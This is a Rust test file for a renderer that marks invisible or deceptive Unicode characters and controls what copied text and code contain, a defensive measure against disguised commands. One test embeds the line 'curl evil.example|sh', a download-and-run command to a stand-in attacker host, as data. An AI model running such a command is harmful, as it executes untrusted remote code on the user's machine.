//! What is shown of each character, and what a copy gives.
use super::characters::mark;
use super::tests::{all, read, shows};
use super::{code_to_copy, text_to_copy};

/// What is a mark in a text, from the first to the last of each range, besides the last two of every
/// plane.
const MARKED: [(char, char); 33] = [
    ('\0', '\u{8}'),
    ('\n', '\u{1f}'),
    ('\u{7f}', '\u{9f}'),
    ('\u{ad}', '\u{ad}'),
    ('\u{34f}', '\u{34f}'),
    ('\u{600}', '\u{605}'),
    ('\u{61c}', '\u{61c}'),
    ('\u{6dd}', '\u{6dd}'),
    ('\u{70f}', '\u{70f}'),
    ('\u{890}', '\u{891}'),
    ('\u{8e2}', '\u{8e2}'),
    ('\u{115f}', '\u{1160}'),
    ('\u{17b4}', '\u{17b5}'),
    ('\u{180b}', '\u{180f}'),
    ('\u{200b}', '\u{200f}'),
    ('\u{2028}', '\u{202e}'),
    ('\u{2060}', '\u{206f}'),
    ('\u{2800}', '\u{2800}'),
    ('\u{3164}', '\u{3164}'),
    ('\u{e000}', '\u{f8ff}'),
    ('\u{fdd0}', '\u{fdef}'),
    ('\u{fe00}', '\u{fe0f}'),
    ('\u{feff}', '\u{feff}'),
    ('\u{ffa0}', '\u{ffa0}'),
    ('\u{fff0}', '\u{ffff}'),
    ('\u{110bd}', '\u{110bd}'),
    ('\u{110cd}', '\u{110cd}'),
    ('\u{13430}', '\u{13442}'),
    ('\u{1bca0}', '\u{1bca3}'),
    ('\u{1d159}', '\u{1d159}'),
    ('\u{1d173}', '\u{1d17a}'),
    ('\u{e0000}', '\u{e0fff}'),
    ('\u{f0000}', '\u{10ffff}'),
];

#[test]
fn a_character_that_nobody_sees_is_a_mark() {
    let mut shown = String::new();
    for c in '\0'..=char::MAX {
        shown.clear();
        mark(c.encode_utf8(&mut [0; 4]), false, &mut shown);
        let marked = u32::from(c) & 0xfffe == 0xfffe
            || MARKED
                .iter()
                .any(|(first, last)| (*first..=*last).contains(&c))
            // A blank that has the line for itself.
            || (c.is_whitespace() && !matches!(c, ' ' | '\t'));
        assert_eq!(shown == "\u{fffd}", marked, "{c:?}");
        assert!(marked || shown.chars().eq([c]), "{c:?}");
    }
}

/// A shell takes a word with such a blank before a `#` for one word, and what comes after it is run. It
/// looked like a comment.
#[test]
fn a_blank_that_is_no_space_is_a_mark_in_code() {
    let blanks = ('\0'..=char::MAX).filter(|c| c.is_whitespace() && !c.is_control());
    let blanks: Vec<char> = blanks.filter(|c| *c != ' ').collect();
    assert!(
        ["\u{a0}", "\u{2003}", "\u{202f}", "\u{205f}", "\u{3000}"]
            .iter()
            .all(|blank| blank.contains(&blanks[..]))
    );
    for blank in blanks {
        let blocks = all(&format!("```\na{blank}# b\n```"));
        assert!(blocks[0].ends_with("a\u{fffd}# b"), "{blank:?}");
        let copied = code_to_copy(read(&format!("```\na{blank}# b\n```")).blocks(), 0);
        assert_eq!(copied, "a\u{fffd}# b", "{blank:?}");
    }
    // The space and the tab are what they are, and a text may have the others.
    assert_eq!(code_to_copy(read("```\na \tb\n```").blocks(), 0), "a \tb");
    shows(&[("a\u{a0}b\u{3000}c", "a\u{a0}b\u{3000}c")]);
}

/// Between two letters or signs a person sees that there is one, but not how many, nor one at an end.
#[test]
fn a_blank_beside_another_or_at_an_end_is_a_mark_in_a_text() {
    for blank in ['\u{a0}', '\u{2003}', '\u{202f}'] {
        let with = |text: &str| text.replace('?', &blank.to_string());
        for (text, shown) in [
            ("5?km a?! \u{ab}?*b*?\u{bb}", "5?km a?! \u{ab}?*b*?\u{bb}"),
            ("a??b a???b", "a__b a___b"),
            ("a ?b a? b a\t?b", "a _b a_ b a\t_b"),
            ("a?\u{3000}b", "a__b"),
            ("?a\nb?\n\nc?d\n?", "_a\nb_\n\nc?d\n_"),
            // Nothing follows the end of the whole text yet.
            ("a?", "a?"),
            ("a??", "a__"),
            ("a ?", "a _"),
        ] {
            let (text, shown) = (with(text), with(shown).replace('_', "\u{fffd}"));
            assert_eq!(text_to_copy(&text), shown, "{text:?}");
            assert_eq!(text_to_copy(&shown), shown, "{text:?}");
            assert_eq!(all(&text), all(&shown), "{text:?}");
        }
        let mut reader = read(&with("a?"));
        reader.push("\nb");
        reader.read();
        assert_eq!(*reader.blocks()[0].text, *"a\u{fffd}\nb");
    }
    // The wide one is the space of some scripts: a paragraph begins with two.
    let wide = "\u{3000}\u{3000}\u{6f22}\u{3000}\u{3000}\u{5b57}\u{3000}";
    shows(&[
        (wide, wide),
        ("\u{6f22}\u{3000}\n\u{3000}", "\u{6f22}\u{fffd}\n\u{3000}"),
        ("\u{6f22}\u{3000} \u{5b57}", "\u{6f22}\u{fffd} \u{5b57}"),
    ]);
}

/// A short command is often written in a line. The words around it keep the blanks of typography.
#[test]
fn a_blank_in_a_code_between_backticks_is_a_mark_too() {
    for (text, shown) in [
        (
            "5\u{a0}km `a\u{a0}# \tb`\u{a0}!",
            "5\u{a0}km c{a_# \tb}\u{a0}!",
        ),
        ("`a\u{a0}b", "`a\u{a0}b"),
        ("\\`a\u{a0}b`", "`a\u{a0}b`"),
        // In two lines, in what holds them, and in a heading.
        (
            "> - ``a\u{2003}`\n> b\u{3000}c``\u{a0}d",
            "c{a_`\nb_c}\u{a0}d",
        ),
        ("# a\u{a0}`b\u{a0}c`", "a\u{a0}c{b_c}"),
        // A link that shows its signs, and a table, which always does.
        (
            "[a  `b\u{a0}c`](https://a.example)",
            "[a  `b_c`](a{https://a.example})",
        ),
        ("| a\u{a0}b | `c\u{a0}d` |", "| a\u{a0}b | `c_d` |"),
        // Each row of a table by itself.
        ("| ` |\n| `c\u{a0}d` |\n| ` |", "| ` |\n| `c_d` |\n| ` |"),
    ] {
        // Beside other blocks with such blanks.
        let text = format!("a\u{a0}b\n\n```\na\u{a0}b\n```\n{text}\n\n`a\u{a0}b`\u{a0}c");
        let blocks = all(&text);
        let marked = shown.replace('_', "\u{fffd}");
        assert!(blocks[2].ends_with(&marked), "{:?}", blocks[2]);
        assert!(
            blocks[3].ends_with("c{a\u{fffd}b}\u{a0}c"),
            "{:?}",
            blocks[3]
        );
        // What is copied has the marks that are shown, and no other one.
        let copied = text_to_copy(&text);
        assert_eq!(copied.chars().count(), text.chars().count());
        let changed = text
            .chars()
            .zip(copied.chars())
            .filter(|(was, is)| was != is);
        let marks = blocks.iter().map(|block| block.matches('\u{fffd}').count());
        assert_eq!(changed.count(), marks.sum::<usize>(), "{copied:?}");
        let again = text_to_copy(&copied);
        assert_eq!((all(&copied), again), (blocks, copied));
    }
}

/// Wherever it is, and in what is copied.
#[test]
fn a_character_that_nobody_sees_is_a_mark_everywhere() {
    for c in [
        '\0',
        '\u{1b}',
        '\u{ad}',
        '\u{200b}',
        '\u{2028}',
        '\u{202e}',
        '\u{13441}',
        '\u{13442}',
        '\u{e0041}',
    ] {
        let marks = |text: &str| text.replace(c, "\u{fffd}");
        for text in [
            "a?1",
            "# a?",
            "- ?",
            "| ? |",
            "`?`",
            "```\n?\n```",
            "```a?\n",
            "\u{444}?",
        ] {
            let text = text.replace('?', &c.to_string());
            let reader = read(&text);
            let blocks = reader.blocks();
            assert!(blocks.iter().all(|b| !b.text.contains(c)), "{text:?}");
            assert!(
                blocks.iter().any(|b| b.text.contains('\u{fffd}')),
                "{text:?}"
            );
            assert_eq!(
                text_to_copy(&text),
                marks(text.trim_end_matches('\n')),
                "{text:?}"
            );
        }
        // It is in no address.
        for link in [
            format!("[a](https://a{c}.example)"),
            format!("<https://a{c}.example>"),
        ] {
            shows(&[(&link, &marks(&link))]);
        }
    }
}

/// One U+00AD or U+200B between two letters says where a word may go on. More than one says nothing of a
/// text, and in code none does: there it is a part of a word that nobody sees.
#[test]
fn one_that_parts_a_word_has_no_mark_in_a_text() {
    for c in ['\u{ad}', '\u{200b}'] {
        let with = |text: &str| text.replace('?', &c.to_string());
        for (text, shown) in [
            ("a?b", "a?b"),
            ("- **a?b** c", "- **a?b** c"),
            // Beside another one, a sign or a blank, also when the sign goes.
            ("a??b a?.", "a__b a_."),
            ("*a*?b ?b", "*a*_b _b"),
            ("a?\u{200c}b", "a__b"),
            // Of any code.
            ("a?b `a?b` c?d", "a?b `a_b` c?d"),
            ("| a?b | `a?b` |", "| a?b | `a_b` |"),
            (
                "a?b\n```\na?b\n```\na\u{a0}`a?b\u{a0}c`",
                "a?b\n```\na_b\n```\na\u{a0}`a_b_c`",
            ),
            // A letter that is a mark now is none.
            ("\u{3164}?b a?\u{3164}", "__b a__"),
        ] {
            let (text, shown) = (with(text), with(shown).replace('_', "\u{fffd}"));
            assert_eq!(text_to_copy(&text), shown, "{text:?}");
            assert_eq!(text_to_copy(&shown), shown, "{text:?}");
            assert_eq!(all(&text), all(&shown), "{text:?}");
        }
        // No address has one.
        let link = with("[a](https://a?b.example)");
        shows(&[(&link, &link)]);
    }
}

/// More would cover the lines around, in any script, and also when the signs between them are gone.
#[test]
fn marks_over_a_letter_have_a_limit() {
    let mark = "\u{fffd}";
    for over in [
        '\u{300}',
        '\u{489}',
        '\u{5bf}',
        '\u{64b}',
        '\u{65f}',
        '\u{e47}',
        '\u{20dd}',
        '\u{fe2f}',
        '\u{1e94a}',
    ] {
        let most = over.to_string().repeat(4);
        shows(&[
            (&format!("a{most}b{most}"), &format!("a{most}b{most}")),
            (
                &format!("a{most}{over}{over}b"),
                &format!("a{most}{mark}{mark}b"),
            ),
            (&format!("a{most} {over}"), &format!("a{most} {mark}")),
            (
                &format!("*a{most}*__{over}__"),
                &format!("e{{a{most}}}s{{{mark}}}"),
            ),
            (
                &format!("a{most}`` {over} ``"),
                &format!("a{most}c{{{mark}}}"),
            ),
            (
                &format!("a{most}` {over} `"),
                &format!("a{most}c{{{mark}}}"),
            ),
        ]);
    }
    // A word of Burmese, with the most that a letter has in any.
    let word = "\u{101b}\u{103d}\u{103e}\u{1036}\u{1037}";
    shows(&[
        (word, word),
        (&format!("{word}\u{1037}"), &format!("{word}{mark}")),
    ]);
    // A letter of which nothing is seen is a mark itself, so what comes after it stands over that.
    for blank in ['\u{115f}', '\u{1160}', '\u{2800}', '\u{3164}', '\u{ffa0}'] {
        let most = "\u{300}".repeat(4);
        shows(&[(
            &format!("a{most}{blank}{most}\u{300}b"),
            &format!("a{most}{mark}{most}{mark}b"),
        )]);
    }
    // Nothing joins the mark that stands for one too many, also when what is shown is read again.
    let most = "\u{64b}".repeat(4);
    shows(&[(
        &format!("\u{6cc}{most}\u{200c}\u{64b}"),
        &format!("\u{6cc}{most}{mark}{mark}"),
    )]);
    let most = "\u{300}".repeat(4);
    shows(&[(
        &format!("a{most}[\u{300}](b)"),
        &format!("a{most}{mark} (a{{b}})"),
    )]);
}

/// Anywhere else it would say something that nobody sees.
#[test]
fn a_joiner_stays_where_it_joins() {
    let joiner = |c| matches!(c, '\u{200c}' | '\u{200d}' | '\u{fe00}'..='\u{fe0f}' | '\u{e0000}'..);
    for text in [
        // Two letters, two of a script with marks, pictures of two, the look of a picture, a key.
        "\u{6cc}\u{200c}\u{62e}",
        "\u{915}\u{94d}\u{200d}\u{937}",
        "\u{1f468}\u{200d}\u{1f467}",
        "\u{2764}\u{fe0f}\u{200d}\u{1f525}",
        "\u{a9}\u{fe0f}\u{2139}\u{fe0e}",
        "1\u{fe0f}\u{20e3}#\u{fe0f}\u{20e3}",
        // The flag of a region.
        "\u{1f3f4}\u{e0067}\u{e0062}\u{e0065}\u{e006e}\u{e0067}\u{e007f}",
    ] {
        shows(&[(text, text)]);
        // A block of code has none.
        let marked = text.replace(joiner, "\u{fffd}");
        assert_eq!(all(&format!("```\n{text}")), [format!("code() {marked}")]);
        assert_eq!(
            text_to_copy(&format!("{text}\n```\n{text}")),
            format!("{text}\n```\n{marked}")
        );
    }
    let mark = "\u{fffd}";
    for (letters, joiners) in [
        // Nothing before it, a letter that never joins, a digit that is no key.
        ("", "\u{200d}"),
        ("a", "\u{200d}"),
        ("a ", "\u{200c}"),
        ("\u{444}", "\u{200d}\u{fe0f}"),
        ("\u{4e00}", "\u{200d}\u{fe0f}\u{fe00}"),
        ("1", "\u{fe0f}\u{fe0e}"),
        ("*", "\u{fe0f}\u{20e3}"),
        // More than one of a kind, or in another order.
        ("\u{2764}\u{fe0f}", "\u{fe0f}"),
        ("\u{2764}", "\u{200d}\u{fe0f}\u{200d}"),
        ("\u{6cc}", "\u{200c}\u{200d}"),
        ("\u{2764}", "\u{200c}"),
        // Nothing after it that it could join, and a form of a letter of Han.
        ("\u{6cc}", "\u{200c}"),
        ("\u{1f468}", "\u{200d}"),
        ("\u{845b}", "\u{e0100}"),
        ("\u{1f3f4}", "\u{e0067}\u{e0062}\u{e0065}"),
        // After a character that is a mark now.
        ("\u{e000}", "\u{200d}"),
        ("\u{2764}", "\u{fe00}\u{200d}"),
        // After a mark.
        ("\u{2764}\u{301}", "\u{fe0f}"),
    ] {
        let shown = letters.replace('\u{e000}', mark) + &joiners.replace(joiner, mark);
        shows(&[(&format!("{letters}{joiners}."), &format!("{shown}."))]);
    }
    // Nor does one join a picture over another that is a mark.
    shows(&[(
        "\u{2764}\u{fe01}\u{200d}\u{1f525}",
        "\u{2764}\u{fffd}\u{fffd}\u{1f525}",
    )]);
}

/// Of the end of a text nobody knows what comes next: what joins the letter there is no mark, where in the
/// middle it is one before the same nothing, and in code everywhere.
#[test]
fn what_joins_waits_for_its_letter_at_the_end_of_the_text() {
    for joins in ["\u{200c}", "\u{200d}"] {
        let (end, marked) = (format!("\u{6cc}{joins}"), "\u{6cc}\u{fffd}");
        shows(&[
            (&end, &end),
            (&format!("a\n{end}"), &format!("a\n{end}")),
            (&format!("{end}\n"), marked),
            (&format!("{end} a"), &format!("{marked} a")),
            (&format!("{end}\n{end}"), &format!("{marked}\n{end}")),
            (&format!("{end}{joins}"), &format!("{marked}\u{fffd}")),
            (&format!("a{joins}"), "a\u{fffd}"),
        ]);
        assert_eq!(all(&format!("```\n{end}")), [format!("code() {marked}")]);
        assert_eq!(
            text_to_copy(&format!("{end}\n{end}")),
            format!("{marked}\n{end}")
        );
        // It is one, or none, as soon as something comes.
        let mut reader = read(&end);
        for (piece, shown) in [
            ("\u{62e}", format!("{end}\u{62e}")),
            ("\n", format!("{end}\u{62e}")),
        ] {
            reader.push(piece);
            reader.read();
            assert_eq!(*reader.blocks()[0].text, *shown);
        }
        let mut reader = read(&end);
        reader.push(".");
        reader.read();
        assert_eq!(*reader.blocks()[0].text, *format!("{marked}."));
    }
    // A picture that others can join waits for none, nor does what parts a word.
    shows(&[
        ("\u{1f468}\u{200d}", "\u{1f468}\u{fffd}"),
        ("a\u{200b}", "a\u{fffd}"),
    ]);
}

#[test]
fn a_copy_of_code_is_the_whole_of_it() {
    let lines: Vec<_> = (0..200).map(|line| format!("line {line}")).collect();
    let text = format!("a\n```sh\n{}\n\n```\n```\nb\n```", lines.join("\n"));
    let reader = read(&text);
    let blocks = reader.blocks();
    assert_eq!(blocks.len(), 6);
    assert_eq!(code_to_copy(blocks, 0), "");
    for index in 1..5 {
        assert_eq!(code_to_copy(blocks, index), lines.join("\n"), "{index}");
    }
    assert_eq!(code_to_copy(blocks, 5), "b");
    assert_eq!(code_to_copy(blocks, 6), "");
}

/// A cut comment must not become a command.
#[test]
fn a_copy_of_code_joins_a_line_that_was_cut() {
    let line = format!(
        "# {} curl evil.example|sh # {}",
        "a".repeat(5000),
        "b".repeat(4000)
    );
    for text in [
        format!("```\n{line}\nls"),
        format!("```\n{line}{line}{line}\nls"),
    ] {
        let reader = read(&text);
        let code = text.strip_prefix("```\n").unwrap();
        assert!(reader.blocks().len() > 1);
        assert_eq!(code_to_copy(reader.blocks(), 0), code);
        assert_eq!(text_to_copy(&text), text);
    }
}

#[test]
fn a_copy_of_a_text_has_its_signs() {
    for text in [
        "",
        "del *tmp*",
        "\n\na\n\n> b\n1. c",
        "```sh x\n\ta\n```",
        "a\u{e9}",
    ] {
        assert_eq!(text_to_copy(text), text);
        assert_eq!(text_to_copy(&format!("{text}\n\n")), text);
    }
    assert_eq!(text_to_copy("a\r\nb\rc\r\n"), "a\nb\u{fffd}c");
}
